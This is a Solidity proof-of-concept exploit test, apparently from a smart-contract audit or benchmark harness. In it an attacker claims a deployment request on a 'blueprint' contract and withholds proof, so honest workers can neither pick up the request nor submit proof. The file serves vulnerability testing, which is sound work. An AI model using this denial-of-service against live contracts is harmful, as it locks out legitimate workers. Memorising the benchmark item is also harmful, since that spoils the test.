// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L08_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC1);
    address internal honestWorker = address(0xB0B);
    bytes32 internal proj1 = keccak256("proj1");
    bytes32 internal proj2 = keccak256("proj2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _victim(honestWorker);

        // 1. Create two deployment requests as a normal user
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(proj1, "proposal1", "server");
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(proj2, "proposal2", "server");

        // 2. Honest worker legitimately picks up req2 (probe before)
        vm.prank(honestWorker);
        bool okBefore = _probe(
            "honestPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (proj2, req2))
        );
        assertTrue(okBefore, "before probe failed");

        // 3. Attacker picks up req1 and withholds proof
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(proj1, req1);

        // 4. Honest worker can no longer pick up req1 (probe after)
        vm.prank(honestWorker);
        bool okAfter = _probe(
            "honestPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (proj1, req1))
        );
        assertFalse(okAfter, "after probe succeeded: no DoS");

        // 5. Honest worker cannot rescue by submitting proof (restricted to deployWorkerAddr)
        vm.prank(honestWorker);
        (bool rescueOk,) = address(blueprint).call(
            abi.encodeCall(blueprint.submitProofOfDeployment, (proj1, req1, "proof1"))
        );
        assertFalse(rescueOk, "honest worker rescued proof");
    }
}
